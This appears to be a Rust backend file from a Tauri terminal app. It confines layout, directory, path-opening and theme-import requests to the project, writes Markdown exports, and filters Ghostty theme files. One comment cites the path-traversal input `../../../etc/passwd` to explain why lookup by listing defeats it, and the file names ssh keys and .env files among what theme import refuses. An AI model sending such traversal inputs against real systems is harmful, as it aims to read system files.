            text.push('\n');
        }
        text.push('\n');
        text.push_str(&section);
    }

    let (target, bytes) = write_export(destination, text.as_bytes())?;
    Ok(Export {
        path: target.display().to_string(),
        bytes,
        runs_written: written,
        runs_unresolved: unresolved,
    })
}

/// The entry a workflow handle names, or the reason there is none.
///
/// Matched against the listing discovery just produced and never joined onto the
/// filesystem, which is why `../../../etc/passwd` is not a traversal to catch here: it is
/// simply not in the list. Shared by [`plan_workflow`] and [`export_workflow`] so there
/// is one answer to "which file is this handle", rather than two that can drift.
fn workflow_in<'a>(
    found: &'a block_engine::workspace_dir::Workspace,
    path: &str,
) -> Result<&'a block_engine::Found> {
    found
        .of(block_engine::Member::Workflow)
        .find(|e| {
            e.path
                .strip_prefix(&found.root)
                .unwrap_or(&e.path)
                .to_string_lossy()
                == path
        })
        .ok_or_else(|| {
            CommandError::new(
                "no_such_workflow",
                format!(".tervin/ has no workflow at {path}."),
            )
        })
}

// ============================================================ committed layouts

/// A committed layout's text, as `workspace_layout_read` hands it to the window.
///
/// Rust parses no pane: the window's `fromCommitted` is the one reader of a committed
/// layout's panes, for the reason `workspace_dir.rs`'s `LayoutHeader` gives.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct CommittedLayout {
    /// The bytes discovery hashed into `digest`, from the same read.
    pub text: String,
    /// The canonical repository root the read was made under.
    pub root: PathBuf,
    /// The digest consent was checked against, so a second read can be compared.
    pub digest: String,
}

/// The core of [`workspace_layout_read`]: the text of a listed layout, if consent covers it.
///
/// `found` is the one discovery this request made, and it is taken as an argument so the
/// text returned is the text that discovery hashed: consent is checked against
/// `found.digest`, `path` is matched against `found`'s own layouts and never joined onto
/// the filesystem, and the text comes from the `Found` that read produced. Nothing here
/// opens the file, so a rewrite, a growth or a link swapped in after discovery cannot
/// reach the answer (spec 051 review round 1, (a)2).
pub fn committed_layout(
    store: &block_engine::Store,
    root: &Path,
    found: &block_engine::Workspace,
    path: &str,
) -> std::result::Result<CommittedLayout, CommandError> {
    require_enabled(store, root, &found.digest)?;
    let relative = |p: &Path| {
        p.strip_prefix(&found.root)
            .unwrap_or(p)
            .to_string_lossy()
            .to_string()
    };
    if let Some(problem) = found
        .problems
        .iter()
        .find(|p| p.member == block_engine::Member::Layout && relative(&p.path) == path)
    {
        return Err(CommandError::new("layout_unusable", problem.sentence()));
    }
    let header = found
        .of(block_engine::Member::Layout)
        .find(|e| relative(&e.path) == path)
        .and_then(|e| match &e.document {
            block_engine::Document::Layout(header) => Some(header),
            _ => None,
        })
        .ok_or_else(|| {
            CommandError::new(
                "no_such_layout",
                format!(".tervin/ has no layout at {path}."),
            )
        })?;
    Ok(CommittedLayout {
        text: header.text.clone(),
        root: root.canonicalize().map_err(|e| {
            CommandError::new(
                "no_such_path",
                format!("{} cannot be read: {e}", root.display()),
            )
        })?,
        digest: found.digest.clone(),
    })
}

/// Return the text of `.tervin/layouts/<path>` as discovery read it, behind the
/// directory's consent.
///
/// Discovery and then [`committed_layout`], with nothing between: the file is read once,
/// by discovery, and what consent was checked against is what comes back. Opens no pane
/// and types nothing; the window reviews the text and opens only what its review drew.
#[tauri::command]
pub async fn workspace_layout_read(
    state: State<'_, Arc<AppState>>,
    path: String,
) -> Result<CommittedLayout> {
    let root = state.project_root();
    let store = state.store.clone();
    blocking(move || {
        let found = block_engine::workspace_dir::discover(&root);
        committed_layout(&store, &root, &found, &path)
    })
    .await
}

/// Most directories one `workspace_layout_dirs` request may ask about.
///
/// The window sends one per pane, and T041's design (not built yet) refuses a committed
/// layout opening more than 32 panes whole before anything is asked, so a longer list is
/// not one its reader will send. Bounded here as well, because the host does not take
/// that on trust.
pub const MAX_LAYOUT_DIRS: usize = 32;

/// Longest directory string answered, in bytes.
///
/// `PATH_MAX` on Linux; macOS's is 1024. A longer string cannot name a directory on either,
/// so it is refused before it is joined or looked up.
pub const MAX_LAYOUT_DIR_BYTES: usize = 4096;

/// Why a directory a committed layout names does not open where it says.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "snake_case")]
pub enum DirectoryRefusal {
    /// Absolute, empty or holding a NUL: refused without touching the disk.
    NotRelative,
    /// Past [`MAX_LAYOUT_DIR_BYTES`]: refused without touching the disk.
    TooLong,
    /// Nothing is there, or it could not be resolved.
    Missing,
    /// It resolves to something that is not a directory.
    NotADirectory,
    /// It resolves outside the repository; the sentence names where.
    Outside,
}

/// Where one directory a committed layout names would open.
///
/// Untagged, so the window reads `{ written, resolved }` or `{ written, refused,
/// sentence }`, the shape `fromCommitted` takes.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
#[serde(untagged)]
pub enum DirectoryAnswer {
    /// A directory inside the repository, canonicalised.
    Resolved { written: String, resolved: PathBuf },
    /// Anything else, with the review's sentence.
    Refused {
        written: String,
        refused: DirectoryRefusal,
        sentence: String,
    },
}

/// The answers to one `workspace_layout_dirs` request, and the root they were made against.
#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct DirectoryAnswers {
    pub root: PathBuf,
    pub answers: Vec<DirectoryAnswer>,
}

/// The core of [`workspace_layout_dirs`]: where each of `dirs` leads under `root`.
///
/// One answer per string, in order. Joined onto the root and canonicalised, so `..` and a
/// link out of the repository are one case and not one caught and one waved through;
/// answered `resolved` only for a directory inside the canonical root. A bounded
/// observation, not a capability: the spawn that follows changes directory by path, so a
/// link swapped in after this answer is followed, and the review says the directory was
/// "resolved and contained at the last check before the shell starts", no more.
pub fn committed_directories(
    root: &Path,
    dirs: &[String],
) -> std::result::Result<Vec<DirectoryAnswer>, CommandError> {
    if dirs.len() > MAX_LAYOUT_DIRS {
        return Err(CommandError::new(
            "too_many_directories",
            format!(
                "A committed layout names at most {MAX_LAYOUT_DIRS} directories, one per pane; \
                 this asked about {}.",
                dirs.len()
            ),
        ));
    }
    let canonical_root = root.canonicalize().map_err(|e| {
        CommandError::new(
            "no_such_path",
            format!("{} cannot be read: {e}", root.display()),
        )
    })?;
    Ok(dirs
        .iter()
        .map(|written| answer_directory(&canonical_root, written))
        .collect())
}

/// One answer of [`committed_directories`], against a root already canonicalised.
fn answer_directory(root: &Path, written: &str) -> DirectoryAnswer {
    let refuse = |refused: DirectoryRefusal, sentence: String| DirectoryAnswer::Refused {
        written: written.to_string(),
        refused,
        sentence,
    };
    if written.len() > MAX_LAYOUT_DIR_BYTES {
        return refuse(
            DirectoryRefusal::TooLong,
            format!(
                "A directory of {} bytes is longer than any path can be, so it was not looked up.",
                written.len()
            ),
        );
    }
    if written.is_empty() || written.contains('\0') || Path::new(written).is_absolute() {
        return refuse(
            DirectoryRefusal::NotRelative,
            format!("{written:?} is not a directory relative to the repository, so it was not looked up."),
        );
    }
    let resolved = match root.join(written).canonicalize() {
        Ok(resolved) => resolved,
        Err(e) => {
            return refuse(
                DirectoryRefusal::Missing,
                format!("{written} is not in this checkout: {e}."),
            )
        }
    };
    if !resolved.starts_with(root) {
        return refuse(
            DirectoryRefusal::Outside,
            format!(
                "{written} leads to {}, which is outside the repository.",
                resolved.display()
            ),
        );
    }
    if !resolved.is_dir() {
        return refuse(
            DirectoryRefusal::NotADirectory,
            format!("{written} is not a directory."),
        );
    }
    DirectoryAnswer::Resolved {
        written: written.to_string(),
        resolved,
    }
}

/// Say where each directory a committed layout names leads, in the open project.
///
/// Not behind consent: it says where a directory in the open project leads, which
/// `fs_list_dir` already says, destination included; it returns no file contents, opens no
/// pane and types nothing (review round 2, question c).
#[tauri::command]
pub async fn workspace_layout_dirs(
    state: State<'_, Arc<AppState>>,
    dirs: Vec<String>,
) -> Result<DirectoryAnswers> {
    let root = state.project_root();
    blocking(move || {
        let answers = committed_directories(&root, &dirs)?;
        Ok(DirectoryAnswers {
            root: root.canonicalize()?,
            answers,
        })
    })
    .await
}

/// The section an export with output appends, and how many runs each half of it holds.
///
/// Markdown assembled here rather than in `block_engine::notebook`, which owns the
/// *notebook* format: this is not that format and must not become it. What comes out is a
/// document for a reader, and the one rule it borrows is how wide a fence has to be, so a
/// run that printed backticks cannot cut the file in half.
fn runs_section(
    store: &block_engine::Store,
    notebook: &block_engine::Notebook,
) -> (String, usize, usize) {
    let mut lines: Vec<String> = vec![
        "## What each run printed".to_string(),
        String::new(),
        OUTPUT_DISCLOSURE.to_string(),
        String::new(),
    ];
    let mut written = 0;
    let mut unresolved = 0;
    let mut any = false;

    for (index, cell) in notebook.cells().enumerate() {
        if cell.runs.is_empty() {
            // A cell nobody ran has nothing under a heading about what runs printed.
            // Said once below rather than repeated as an empty section per cell.
            continue;
        }
        any = true;
        lines.push(format!("### Cell {}", index + 1));
        lines.push(String::new());
        let fence = "`".repeat(block_engine::notebook::fence_width(&cell.command));
        lines.push(format!("{fence}sh"));
        lines.extend(cell.command.split('\n').map(str::to_string));
        lines.push(fence);
        lines.push(String::new());

        for run in &cell.runs {
            let (body, resolved) = export_run(store, cell, run);
            if resolved {
                written += 1;
            } else {
                unresolved += 1;
            }
            lines.extend(body);
            lines.push(String::new());
        }
    }

    if !any {
        lines.push(
            "No run is recorded in this notebook, so there is nothing under this heading."
                .to_string(),
        );
        lines.push(String::new());
    }

    (lines.join("\n"), written, unresolved)
}

/// One recorded run as the export writes it, and whether its output is in the file.
///
/// Three outcomes and three different paragraphs, for the reason the panel keeps them
/// apart: a Block this machine does not have and a Block whose output could not be read
/// are not the same fact, and neither is "it ran and here is what it said".
fn export_run(
    store: &block_engine::Store,
    cell: &block_engine::notebook::Cell,
    run: &block_engine::notebook::RunRef,
) -> (Vec<String>, bool) {
    let id = tervin_core::BlockId::from_external(run.block_id.clone());
    let Some(block) = store.get_block(&id).ok().flatten() else {
        // The file's own claims, and the two reasons it cannot be resolved — deliberately
        // not "aged out", because retention dropping the id and the reference arriving
        // with somebody else's commit are indistinguishable from here.
        let mut claim = format!("Recorded here: {}", run.status.as_deref().unwrap_or("ran"));
        if let Some(exit) = run.exit_code {
            claim.push_str(&format!(" · exit {exit}"));
        }
        if let Some(at) = &run.at {
            claim.push_str(&format!(" · {at}"));
        }
        return (
            vec![
                claim,
                String::new(),
                format!(
                    "Block {} is not in this machine's history, so what it printed is not in \
                     this file. It may have passed the history retention setting, or the run \
                     may have happened on another machine and arrived here with the file.",
                    run.block_id
                ),
            ],
            false,
        );
    };

    let mut body = vec![format!(
        "{}{} · {} · Block {}",
        block.status.label(),
        block
            .exit_code
            .map(|code| format!(" · exit {code}"))
            .unwrap_or_default(),
        block.started_at.to_rfc3339(),
        block.id.as_str()
    )];

    // Only when they differ, and then in full: the approval sheet can edit a command on
    // its way to the prompt, and a cell can be rewritten afterwards. A reader comparing
    // output against a command it did not come from is the thing to prevent.
    if block.command != cell.command {
        body.push(String::new());
        body.push("Submitted as:".to_string());
        body.push(String::new());
        let fence = "`".repeat(block_engine::notebook::fence_width(&block.command));
        body.push(format!("{fence}sh"));
        body.extend(block.command.split('\n').map(str::to_string));
        body.push(fence);
    }

    let read = match store.read_full_output(&id) {
        Ok(bytes) => bytes,
        Err(e) => {
            // The Block is here and its output is not. Saying "not in this machine's
            // history" would be false, and saying nothing would leave a run that printed
            // something looking like a run that printed nothing.
            body.push(String::new());
            body.push(format!(
                "This machine has Block {} and could not read what it printed: {e}",
                run.block_id
            ));
            return (body, false);
        }
    };

    // Escape sequences come off here, with the routine the preview and the search index
    // already use: three views of one output that have to agree.
    let text = block_engine::parse::strip_ansi(&String::from_utf8_lossy(&read));
    let shown: String = text.chars().take(MAX_EXPORT_RUN_OUTPUT).collect();
    let cut = shown.len() < text.len();

    body.push(String::new());
    if shown.is_empty() {
        // Not an empty fence: a reader cannot tell one of those from a rendering fault.
        body.push("It printed nothing.".to_string());
        return (body, true);
    }
    let fence = "`".repeat(block_engine::notebook::fence_width(&shown));
    body.push(format!("{fence}text"));
    // One trailing newline off, because the closing fence supplies it: output ending in
    // a newline — which nearly all of it does — would otherwise read back with a blank
    // line at the end that the command never printed.
    body.extend(
        shown
            .strip_suffix('\n')
            .unwrap_or(&shown)
            .split('\n')
            .map(str::to_string),
    );
    body.push(fence);
    if cut {
        body.push(String::new());
        body.push(format!(
            "Cut at {MAX_EXPORT_RUN_OUTPUT} characters of {}. Block {} in this machine's \
             history has all of it.",
            text.chars().count(),
            run.block_id
        ));
    }
    (body, true)
}

/// Write an exported document where the user pointed, and answer with the path used.
///
/// The destination is deliberately unconfined — it is the point of the feature, and the
/// audit at the top of this file carries the argument. What bounds this is the other
/// argument: the *contents* are never the caller's. Both commands above write a document
/// `.tervin/` already holds, so the worst this route can do is put a file the user can
/// already read somewhere else on their own disk.
///
/// Three refusals rather than a best effort, each naming what a reader can act on:
///
/// - a relative path, which would resolve against whatever directory Tervin was started
///   from — a place nobody chose and most people could not name;
/// - a destination that is a directory, because `fs::write` reports that as a bare
///   "Is a directory" with no path in it;
/// - anything the filesystem refused, carried with the operating system's own message.
///
/// No directory is created. The save dialog hands back a path inside a directory that
/// exists, so a missing parent means something else is wrong, and quietly making
/// directories on somebody's disk is more than an export was asked to do.
fn write_export(destination: &str, text: &[u8]) -> Result<(PathBuf, usize)> {
    let expanded = shellexpand_tilde(destination.trim());
    if expanded.is_empty() {
        return Err(CommandError::new(
            "bad_destination",
            "No file was named, so nothing was written.",
        ));
    }
    let target = PathBuf::from(&expanded);
    if !target.is_absolute() {
        return Err(CommandError::new(
            "bad_destination",
            format!(
                "{expanded} is not an absolute path. Nothing was written: a relative path \
                 would land wherever Tervin was started from, which is not somewhere you \
                 chose."
            ),
        ));
    }
    if target.is_dir() {
        return Err(CommandError::new(
            "bad_destination",
            format!(
                "{} is a directory. Nothing was written; name a file inside it.",
                target.display()
            ),
        ));
    }
    std::fs::write(&target, text).map_err(|e| {
        CommandError::new(
            "export_not_written",
            format!("{} could not be written: {e}", target.display()),
        )
    })?;
    Ok((target, text.len()))
}

// ============================================================ opening paths

/// What happened when the UI asked for a path to be opened.
///
/// A refusal is a value rather than an error. "This is outside your project" is a
/// question for the user; "that file is gone" is a failure. Returning both as `Err`
/// would put them in the same channel and lose the difference.
#[derive(Debug, PartialEq, Eq, Serialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum OpenOutcome {
    /// Handed to the user's own default application for that file type.
    Opened { path: String },
    /// Nothing was opened: the destination is outside both the project root and the
    /// home directory, so the user is asked first.
    ///
    /// `path` is where it *resolves* to, which is what the prompt has to show — the
    /// text that was clicked can be a symlink naming somewhere else entirely.
    NeedsConfirmation { path: String, reason: String },
}

/// Open a path the user clicked in terminal output.
///
/// The webview cannot do this itself. `opener:allow-open-path` is not granted,
/// because a Tauri capability scope is static JSON compiled into the binary while
/// the project root is chosen at runtime by [`set_project_root`] — so "inside the
/// project" is not a scope that can be written there, and what was written instead
/// was `**`. The decision lives here, where the root is known.
///
/// Symlinks are resolved before the comparison, so a link inside the project cannot
/// be used to reach outside it. That is the rule ACP filesystem access already
/// applies (SECURITY.md), and two rules for the same question should not disagree.
///
/// What this is not: containment of a hostile webview. Anything that can call this
/// command can also pass `confirmed`. What it removes is the standing grant that let
/// any path on disk be opened with none of Tervin's code involved.
#[tauri::command]
pub fn open_path(
    state: State<'_, Arc<AppState>>,
    path: String,
    confirmed: bool,
) -> Result<OpenOutcome> {
    decide_and_open(
        &path,
        &state.project_root(),
        dirs::home_dir().as_deref(),
        confirmed,
        open_with_default_application,
    )
}

/// Hand a path to the user's own default application for that file type.
///
/// The only side effect on this path, and the reason [`decide_and_open`] takes it as
/// a parameter: called for real from a test, it would launch an editor on the
/// machine running `cargo test`. The decision is the thing under test; this is the
/// thing it decides about.
fn open_with_default_application(path: &Path) -> Result<()> {
    tauri_plugin_opener::open_path(path, None::<&str>)
        .map_err(|e| CommandError::new("open_failed", e))
}

/// Show a path in Finder rather than opening it.
///
/// The same decision [`open_path`] makes and a strictly smaller action, which is the
/// argument for it existing beside that one. Revealing puts a window on a directory
/// listing with the item selected: nothing is executed, no handler is chosen by
/// extension, and a file the user cannot read is a file Finder declines to show. So the
/// answer to "outside the project" is the same question, asked the same way, and a
/// confirmation is honest here for the same reason.
///
/// `reveal_item_in_dir` rather than opening the parent directory. Opening the parent
/// gives a window with nothing selected, and on a directory of four hundred files that
/// is not the same answer to "where is this".
#[tauri::command]
pub fn reveal_path(
    state: State<'_, Arc<AppState>>,
    path: String,
    confirmed: bool,
) -> Result<OpenOutcome> {
    decide_and_open(
        &path,
        &state.project_root(),
        dirs::home_dir().as_deref(),
        confirmed,
        reveal_in_file_manager,
    )
}

/// Select a path in the platform's file manager.
///
/// A parameter to [`decide_and_open`] for the reason [`open_with_default_application`] is
/// one: called for real from a test it would put a Finder window on the machine running
/// `cargo test`.
fn reveal_in_file_manager(path: &Path) -> Result<()> {
    tauri_plugin_opener::reveal_item_in_dir(path).map_err(|e| CommandError::new("reveal_failed", e))
}

/// Resolve `requested`, decide whether it may be opened without asking, and open it.
fn decide_and_open(
    requested: &str,
    project_root: &Path,
    home: Option<&Path>,
    confirmed: bool,
    open: impl FnOnce(&Path) -> Result<()>,
) -> Result<OpenOutcome> {
    let requested = PathBuf::from(shellexpand_tilde(requested));
    let resolved = requested.canonicalize().map_err(|e| {
        CommandError::new(
            "no_such_path",
            format!("{} cannot be opened: {e}", requested.display()),
        )
    })?;

    if !confirmed && !contained_by(&resolved, project_root, home) {
        let reason = if resolved == requested {
            "This path is outside the project and your home directory.".to_string()
        } else {
            format!(
                "{} resolves to a path outside the project and your home directory.",
                requested.display()
            )
        };
        return Ok(OpenOutcome::NeedsConfirmation {
            path: resolved.display().to_string(),
            reason,
        });
    }

    open(&resolved)?;
    Ok(OpenOutcome::Opened {
        path: resolved.display().to_string(),
    })
}

/// Whether `path` lies inside the project root or the home directory.
///
/// Home is included because a path printed by a command the user ran in their own
/// terminal is usually theirs; what the boundary excludes is system locations, other
/// users, and mounted volumes — the destinations where "I clicked a file name" and
/// "something opened" should not be the same event.
///
/// Both roots are canonicalised first. On macOS a temporary directory is reached
/// through `/var`, which is a symlink to `/private/var`, so a prefix test against the
/// unresolved form reports "outside" for a path that is plainly inside.
pub(crate) fn contained_by(path: &Path, project_root: &Path, home: Option<&Path>) -> bool {
    [Some(project_root), home]
        .into_iter()
        .flatten()
        .filter_map(|root| root.canonicalize().ok())
        // Component-wise, not textual: `/w/project-two` is not inside `/w/project`.
        .any(|root| path.starts_with(root))
}

/// Whether `path` is inside a worktree Tervin cut for a Thread.
///
/// `worktrees` comes from [`AppState::worktree_roots`], which holds only checkouts
/// this process created and has not removed. That is the entire grant: a Thread's
/// work is outside the project by design, and this is how a question about it is
/// answered without also answering questions about the rest of the disk.
///
/// Canonicalised the same way [`contained_by`] canonicalises, and for the same
/// reason — a temporary directory on macOS is reached through `/var`, which is a
/// symlink to `/private/var`.
fn inside_a_thread_worktree(path: &Path, worktrees: &[PathBuf]) -> bool {
    worktrees
        .iter()
        .filter_map(|root| root.canonicalize().ok())
        .any(|root| path.starts_with(root))
}

/// Whether a resolved `path` is in the open project or a Thread's worktree.
///
/// The one answer [`confined_to_project`] gives about a path somebody named and
/// [`replace_beside`] gives about the directory it is holding, so the check before a
/// write and the check at it cannot come to disagree.
fn inside_project(path: &Path, project_root: &Path, thread_worktrees: &[PathBuf]) -> bool {
    contained_by(path, project_root, None) || inside_a_thread_worktree(path, thread_worktrees)
}

/// Resolve a directory the webview asked about, refusing anything outside the project.
///
/// `None` means the project root itself, and it is returned unresolved. That value is
/// Tervin's own rather than the webview's, and canonicalising it here would change
/// every path the explorer displays from the one the user opened into its symlink
/// destination — a cosmetic change to the answer, from a function whose job is to
/// decide whether to answer at all.
///
/// Anything else is canonicalised before the comparison, which is the whole point:
/// `..` and a symlink out of the tree become one case instead of one caught and one
/// waved through. It is the rule [`decide_and_open`] applies and the rule SECURITY.md
/// states for ACP filesystem access; three answers to the same question would
/// eventually be three different answers.
///
/// Home is deliberately not a second root here, unlike [`open_path`]. Clicking a path
/// printed in your own terminal is a request about one named file; these commands
/// enumerate, and "list anything under my home directory" is a wider grant than
/// either caller has a use for.
///
/// `thread_worktrees` is the one widening, and it is narrow on purpose. A Thread's
/// edits live in a checkout outside the project ([`tervin_core::paths::worktrees_dir`]),
/// so a confinement that knew only about the project root would refuse every question
/// about the work agents are actually doing. What is accepted is a directory Tervin
/// itself created and still holds in [`AppState::worktrees`] — the registry, never the
/// shape of the path. `worktrees_dir()` is a directory anyone can name a child of, and
/// "it looks like one of ours" is a check the caller can satisfy by typing.
fn confined_to_project(
    requested: Option<String>,
    project_root: &Path,
    thread_worktrees: &[PathBuf],
) -> Result<PathBuf> {
    let Some(requested) = requested else {
        return Ok(project_root.to_path_buf());
    };
    let requested = PathBuf::from(shellexpand_tilde(&requested));
    let resolved = requested.canonicalize().map_err(|e| {
        CommandError::new(
            "no_such_path",
            format!("{} cannot be read: {e}", requested.display()),
        )
    })?;

    if !inside_project(&resolved, project_root, thread_worktrees) {
        // The resolved path is named whenever it differs, for the reason the open
        // prompt names it: when a link is involved, it is the only string in the
        // exchange that says where the request actually went.
        let message = if resolved == requested {
            format!("{} is outside the open project.", requested.display())
        } else {
            format!(
                "{} resolves to {}, which is outside the open project.",
                requested.display(),
                resolved.display()
            )
        };
        return Err(CommandError::new("outside_project", message));
    }
    Ok(resolved)
}

fn shellexpand_tilde(path: &str) -> String {
    match path.strip_prefix("~/") {
        Some(rest) => dirs::home_dir()
            .map(|h| h.join(rest).display().to_string())
            .unwrap_or_else(|| path.to_string()),
        None => path.to_string(),
    }
}

/// The first line of something, short enough for a place that has one line to give.
///
/// Eighty characters because every caller is a notification body or a one-line summary,
/// and Notification Center wraps a body to about three lines before truncating it —
/// long enough for a command anyone typed, short enough that a heredoc pasted into one
/// does not push the line under it off the banner.
///
/// `pub(crate)` for `macos::notify::approval::banner`, which composes the third of
/// those bodies. One bound in one place: two would drift, and the drift would only be
/// visible on a banner nobody can screenshot from a test.
pub(crate) fn first_line(text: &str) -> String {
    let line = text.lines().next().unwrap_or("").trim();
    if line.chars().count() > 80 {
        line.chars().take(80).collect::<String>() + "…"
    } else {
        line.to_string()
    }
}

/// A held action as the banner and the menu bar extra list it: its first line, and a mark
/// when that line is not all of it (#260).
///
/// Neither surface approves, so this is a label rather than a consent; the mark is what
/// stops a multi-line action reading as the one command it begins with.
pub(crate) fn approval_label(action: &str) -> String {
    let first = first_line(action);
    match action.lines().count().saturating_sub(1) {
        0 if action.contains(['\n', '\r']) => format!("{first} (continues)"),
        0 => first,
        1 => format!("{first} (+1 more line)"),
        more => format!("{first} (+{more} more lines)"),
    }
}

// ============================================================ themes

/// Where an exported theme is written.
///
/// Resolved rather than written down, here and in the interface: `config_dir` is
/// platform-dependent, so a path in a sentence is a path that is wrong somewhere.
/// [`theme_export`] returns the path it used, and the editor shows that.
fn themes_dir() -> PathBuf {
    tervin_core::paths::config_dir().join("themes")
}

/// The longest theme id that may become a file name.
///
/// A file name is one path component, and every filesystem Tervin runs on caps a
/// component at 255 bytes. Sixty-four leaves room for the `.json` suffix several times
/// over and is already longer than a name anyone types. The cap is repeated here rather
/// than trusted from the editor because this is the side that opens the file.
const MAX_THEME_ID: usize = 64;

/// The largest theme file that will be read.
///
/// The fifteen shipped themes serialise to about 1.5 KB each. 256 KiB is a hundred
/// times the largest theme anybody will hand-write, and small enough that a file chosen
/// by mistake — a core dump, a recording — is refused by its size before any of it is
/// read into memory.
const MAX_THEME_FILE: u64 = 256 * 1024;

/// Whether `id` can be a file name, which is what an exported theme's id becomes.
///
/// A whitelist rather than a search for `..` and `/`, because the question is which ids
/// are safe and a blacklist answers a different question every time a platform gives a
/// character a meaning. `ui/src/design/theme-file.ts` applies the same rule so the
/// editor can say so before a write is attempted; what it can produce is a subset of
/// what this accepts, so the two cannot disagree about a theme the editor made.
fn theme_id_is_a_file_name(id: &str) -> bool {
    !id.is_empty()
        && id.len() <= MAX_THEME_ID
        && id
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
        && !id.starts_with(['-', '_'])
}

/// Write a theme document to `dir`, named after its own id, and return the path.
///
/// `dir` is a parameter for the reason [`decide_and_open`] takes its opener: called for
/// real from a test this would write into the config directory of whoever ran
/// `cargo test`. The command passes [`themes_dir`] and the tests pass a temporary one.
///
/// The text is stored exactly as the editor produced it rather than re-serialised here.
/// Re-serialising would need a second definition of a theme in Rust, and the two would
/// eventually disagree about which fields exist; the format has one owner, and it is
/// `ui/src/design/theme-file.ts`.
fn write_theme_file(dir: &Path, theme: &str) -> Result<PathBuf> {
    let document: serde_json::Value = serde_json::from_str(theme)
        .map_err(|e| CommandError::new("not_a_theme", format!("this is not a theme: {e}")))?;
    let id = document
        .get("id")
        .and_then(|value| value.as_str())
        .unwrap_or_default();
    if !theme_id_is_a_file_name(id) {
        return Err(CommandError::new(
            "bad_theme_id",
            format!(
                "{id:?} cannot be a file name, and a theme is exported under its id. \
                 Use letters, digits, - and _, up to {MAX_THEME_ID} characters."
            ),
        ));
    }

    std::fs::create_dir_all(dir).map_err(|e| {
        CommandError::new(
            "export_failed",
            format!("{} could not be created: {e}", dir.display()),
        )
    })?;
    let path = dir.join(format!("{id}.json"));
    std::fs::write(&path, theme).map_err(|e| {
        CommandError::new(
            "export_failed",
            format!("{} could not be written: {e}", path.display()),
        )
    })?;
    Ok(path)
}

/// Whether a JSON document is shaped like a theme.
///
/// Three names and one table, and nothing about which colours are in them. What a theme
/// must carry is stated once, in `describePaletteProblem` in `ui/src/design/themes.ts`;
/// stating it again here would be two lists that drift, with this one quietly refusing a
/// theme the editor would have accepted the day a token is added. This decides whether
/// the file is a theme at all, which is a question the UI cannot ask on its behalf — see
/// [`read_theme_file`] for why it is asked here.
///
/// **The list is deliberately shorter than the format, because the drift this docblock
/// warns about is one this function already had.** It required `appearance` and
/// `surface` until spec 20.4 renamed the first to `drawnFor` and deleted the second, at
/// which point every file the editor exported was refused on the way back in: export
/// wrote it, import called it "JSON, but not a theme". So the named fields are only the
/// part that has been true of a theme document in *both* formats — a fused pre-20.4
/// theme and a post-20.4 palette each carry these three strings and this table, and
/// `readPaletteFile` accepts both. A version-specific field in this list is a round trip
/// that breaks on the next rename, silently, in the direction nothing tested.
///
/// What replaces the two fields dropped from the list is not a weaker check but a
/// different kind of one: a theme document is **flat**. It is names and colour tables,
/// so every value in it is a string or a table of strings, in both formats and in any
/// later one that is still a list of colours. That is a rule about shape rather than
/// about vocabulary, which is why it can be checked here without a field list to drift —
/// and it is the rule that refuses the file the `nested` case in
/// `a_file_that_is_not_a_theme_is_refused_rather_than_returned` is built from, where the
/// keys are right and a nested object is smuggled under one of them.
///
/// This is a boundary check and not a validator. It is here to keep the command from
/// being a general "read any file" primitive, so it has to refuse an ssh key and an
/// `.env`; deciding whether a theme is *applicable* is `describePaletteProblem`'s, which
/// runs on the text this hands back.
fn looks_like_a_theme(document: &serde_json::Value) -> bool {
    let Some(object) = document.as_object() else {
        return false;
    };
    let named = ["id", "name", "note"]
        .iter()
        .all(|key| object.get(*key).is_some_and(|value| value.is_string()));
    let tabled = object
        .get("ansi")
        .and_then(|value| value.as_object())
        .is_some_and(|table| !table.is_empty() && table.values().all(|v| v.is_string()));
    let flat = object.values().all(|value| match value {
        serde_json::Value::String(_) => true,
        serde_json::Value::Object(table) => table.values().all(|v| v.is_string()),
        _ => false,
    });
    named && tabled && flat
}

/// `#rrggbb`, the one spelling of a colour the two foreign readers in `theme-file.ts` take.
fn hex_colour(value: &str) -> bool {
    value.len() == 7 && value.starts_with('#') && value[1..].bytes().all(|b| b.is_ascii_hexdigit())
}

/// The colour keys besides `palette` that `readGhosttyTheme` accepts.
const GHOSTTY_KEYS: [&str; 6] = [
    "background",
    "foreground",
    "cursor-color",
    "cursor-text",
    "selection-background",
    "selection-foreground",
];

/// A Ghostty theme's colour lines and nothing else, or None when it is not one.
///
/// Every line blank, a comment, or `key = colour` for a colour key `readGhosttyTheme`
/// accepts, so an ssh key, an `.env` or a whole Ghostty config is refused here. What is
/// returned is rebuilt from the colours alone, so a comment or anything else on a line the
/// check skipped never reaches the webview (review of #574).
fn ghostty_colours(text: &str) -> Option<String> {
    let mut kept = String::new();
    for line in text.lines().map(str::trim) {
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let (key, value) = line.split_once('=')?;
        let (key, value) = (key.trim(), value.trim());
        if key == "palette" {
            let (index, colour) = value.split_once('=')?;
            let (index, colour) = (index.trim(), colour.trim());
            let numbered =
                (1..=2).contains(&index.len()) && index.bytes().all(|b| b.is_ascii_digit());
            if !numbered || !hex_colour(colour) {
                return None;
            }
            kept.push_str(&format!("palette = {index}={colour}\n"));
        } else if GHOSTTY_KEYS.contains(&key) && hex_colour(value) {
            kept.push_str(&format!("{key} = {value}\n"));
        } else {
            return None;
        }
    }
    (!kept.is_empty()).then_some(kept)
}

/// Ghostty options a config often sets: the only keys a refusal repeats.
///
/// A fixed list, because a key is text from the file, and one spelled like an option can
/// still be a token (`sk-live-1234 = x`, review round 1) that must not reach the webview.
const GHOSTTY_OPTIONS: [&str; 34] = [
    "adjust-cell-height",
    "background-blur",
    "background-opacity",
    "bold-is-bright",
    "clipboard-read",
    "clipboard-write",
    "command",
    "config-file",
    "confirm-close-surface",
    "copy-on-select",
    "cursor-style",
    "cursor-style-blink",
    "font-family",
    "font-feature",
    "font-size",
    "font-style",
    "keybind",
    "macos-option-as-alt",
    "macos-titlebar-style",
    "minimum-contrast",
    "mouse-hide-while-typing",
    "quit-after-last-window-closed",
    "scrollback-limit",
    "shell-integration",
    "shell-integration-features",
    "term",
    "theme",
    "unfocused-split-opacity",
    "window-decoration",
    "window-padding-x",
    "window-padding-y",
    "window-save-state",
    "window-theme",
    "working-directory",
];

/// What a Ghostty file sets that is not a colour, when the rest of it is a theme.
///
